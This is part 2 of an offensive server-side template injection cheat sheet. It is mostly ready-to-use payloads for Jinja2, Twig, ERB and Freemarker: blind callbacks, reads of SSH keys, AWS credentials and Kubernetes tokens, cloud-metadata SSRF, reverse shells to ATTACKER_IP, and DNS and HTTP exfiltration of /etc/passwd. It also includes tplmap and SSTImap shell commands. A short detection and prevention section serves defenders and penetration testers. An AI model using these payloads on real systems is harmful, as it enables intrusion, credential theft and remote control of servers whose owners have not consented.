# offensive-ssti (continued - part 2)

```php
{{['sleep 5']|map('system')}}             # Twig
```

```ruby
<%= sleep(5) %>                            # ERB
```

Freemarker: assign Execute, invoke with `"sleep 5"`. Thymeleaf: dollar-curly
with `T(java.lang.Thread).sleep(5000)` in preprocessing wrapper.

### 7.2 OOB DNS Callbacks

```python
# Jinja2 -- confirm execution
{{self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://UNIQUE.oastify.com').read()}}

# Jinja2 -- exfiltrate data in subdomain
{{self.__init__.__globals__.__builtins__.__import__('os').popen('nslookup $(whoami).UNIQUE.oastify.com').read()}}
```

```php
{{['curl http://UNIQUE.oastify.com']|map('system')}}    # Twig
```

```ruby
<%= `nslookup #{`whoami`.chomp}.UNIQUE.oastify.com` %>   # ERB
```

### 7.3 Error and Boolean Inference

```python
{{config.__class__.__name__ + 1}}          # Type error leaks data in error page
{{1/0}}                                    # Division by zero with engine info

# Boolean blind -- extract character by character
{% if ''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()[0] == 'r' %}TRUE{% endif %}
```

---

## 8. Chained Exploitation

### 8.1 SSTI to SSRF

```python
# Cloud metadata
{{self.__init__.__globals__.__builtins__.__import__('urllib.request').urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/').read()}}

# Internal service access
{{self.__init__.__globals__.__builtins__.__import__('urllib.request').urlopen('http://internal-api:8080/admin').read()}}
```

### 8.2 SSTI to File Read

```python
{{''.__class__.__mro__[1].__subclasses__()[40]('app.py').read()}}                               # Source code
{{''.__class__.__mro__[1].__subclasses__()[40]('/var/www/config/database.yml').read()}}          # DB creds
{{''.__class__.__mro__[1].__subclasses__()[40]('/home/app/.ssh/id_rsa').read()}}                 # SSH keys
{{''.__class__.__mro__[1].__subclasses__()[40]('/home/app/.aws/credentials').read()}}            # AWS creds
{{''.__class__.__mro__[1].__subclasses__()[40]('/var/run/secrets/kubernetes.io/serviceaccount/token').read()}}  # K8s token
{{''.__class__.__mro__[1].__subclasses__()[40]('/proc/self/environ').read()}}                    # Process env
```

### 8.3 SSTI to Reverse Shell

Jinja2:
```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"').read()}}
```

Freemarker: assign Execute, invoke with
`bash -c {echo,BASE64_REVSHELL}|{base64,-d}|{bash,-i}`.

ERB:
```ruby
<%= require 'socket'; f=TCPSocket.open("ATTACKER_IP",4444).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f) %>
```

### 8.4 SSTI to Privesc Enumeration

```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id && groups').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('sudo -l 2>&1').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('find / -perm -4000 -type f 2>/dev/null').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('uname -a').read()}}
```

### 8.5 SSTI to Data Exfiltration

```python
# Chunked DNS exfil
{{self.__init__.__globals__.__builtins__.__import__('os').popen('cat /etc/passwd | base64 -w0 | cut -c1-60 | xargs -I{} nslookup {}.UNIQUE.oastify.com').read()}}

# HTTP POST exfil
{{self.__init__.__globals__.__builtins__.__import__('os').popen('curl -X POST -d @/etc/passwd http://ATTACKER/exfil').read()}}
```

---

## Detection / Defender View

**Indicators of Attack:**
- Template delimiters in input: `{{`, `{%`, `<%`, `#{`, `#set(`, `<#assign`.
- MRO strings: `__class__`, `__mro__`, `__subclasses__`, `__globals__`, `__builtins__`.
- Java reflection: `getRuntime`, `ProcessBuilder`, `forName`, `T(java.lang`.
- Template errors in responses from user-triggered requests.

**Indicators of Compromise:**
- Unexpected child processes from web workers (`sh`, `bash`, `curl`, `nslookup`).
- New files in `/tmp` or web root created by the app process.
- Outbound connections to callback services or unfamiliar IPs.
- Cloud metadata access from containers that should not query 169.254.169.254.

**Prevention:**
- Never concatenate user input into template strings -- use template variables.
- Block dangerous APIs in CI: `render_template_string()`, `Template()` with
  user input, `Environment.from_string()`.
- Enable sandboxing: Jinja2 `SandboxedEnvironment`, Freemarker `SAFER_RESOLVER`.
- Restrict Twig filters/functions to a safe allowlist.
- Disable `{php}` in Smarty, `compileDebug` in EJS, SpEL preprocessing in Thymeleaf.
- Run apps with minimal privileges, seccomp/AppArmor, read-only root filesystems.
- WAF rules as defense-in-depth (see section 6 for bypass techniques).
- Track CVEs: CVE-2024-22195 (Jinja2 xmlattr bypass), CVE-2024-46507 (Yeti RCE).

---

## Engagement Cheatsheet

| Phase          | Action                                    | Tool / Technique                   |
|----------------|-------------------------------------------|------------------------------------|
| Recon          | Map input reflection points               | Burp Suite, waybackurls, qsreplace |
| Detection      | Inject polyglot and arithmetic probes     | ffuf, Burp Intruder, manual        |
| Fingerprinting | Identify engine via decision tree/errors  | Error signatures, variable probes  |
| Validation     | Confirm server-side execution             | Timing, source inspection          |
| Exploitation   | Apply engine-specific RCE chain           | tplmap, SSTImap, TInjA, manual     |
| Bypass         | Evade WAF/filters                         | Section 6 techniques               |
| Blind          | OOB, time-based, error-based methods      | Burp Collaborator, interactsh      |
| Escalation     | Chain to file read, SSRF, shell, privesc  | Section 8 chains                   |
| Proof          | Non-destructive PoC with unique marker    | DNS callback, unique file          |

### Tool Quick Reference

```bash
# tplmap
python tplmap.py -u 'http://target.example.com/page?name=test'              # Basic scan
python tplmap.py -u 'http://target.example.com/page?name=test' -e jinja2    # Force engine
python tplmap.py -u 'http://target.example.com/page' -d 'name=test'         # POST injection
python tplmap.py -u 'http://target.example.com/page?name=test' --os-cmd id  # Execute command
python tplmap.py -u 'http://target.example.com/page?name=test' --os-shell   # Interactive shell

# SSTImap
python3 sstimap.py -u 'https://target.example.com/page?name=test'           # Auto-detect
python3 sstimap.py -u 'https://target.example.com/page?name=test' -S        # Shell
python3 sstimap.py -u 'https://target.example.com/page?name=test' -C 'id'   # Run command

# Parameter discovery
waybackurls http://target.example.com | qsreplace "ssti{{9*9}}" > fuzz.txt
ffuf -u FUZZ -w fuzz.txt -replay-proxy http://127.0.0.1:8080/ -mr "ssti81"
arjun -u http://target.example.com/page --stable
```

---

## Key References

- PortSwigger Research: https://portswigger.net/research/server-side-template-injection
- PortSwigger SSTI Labs: https://portswigger.net/web-security/server-side-template-injection
- PayloadsAllTheThings SSTI: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- HackTricks SSTI: https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- tplmap: https://github.com/epinna/tplmap
- SSTImap: https://github.com/vladko312/SSTImap
- TInjA: https://github.com/Hackmanit/TInjA
- Jinja2 Sandbox: https://jinja.palletsprojects.com/en/3.1.x/sandbox/
- Spring SpEL: https://docs.spring.io/spring-framework/reference/core/expressions.html
- Freemarker Security: https://freemarker.apache.org/docs/app_faq.html#faq_template_uploading_security
- OWASP SSTI Testing: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Tests/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection
- CWE-1336: https://cwe.mitre.org/data/definitions/1336.html
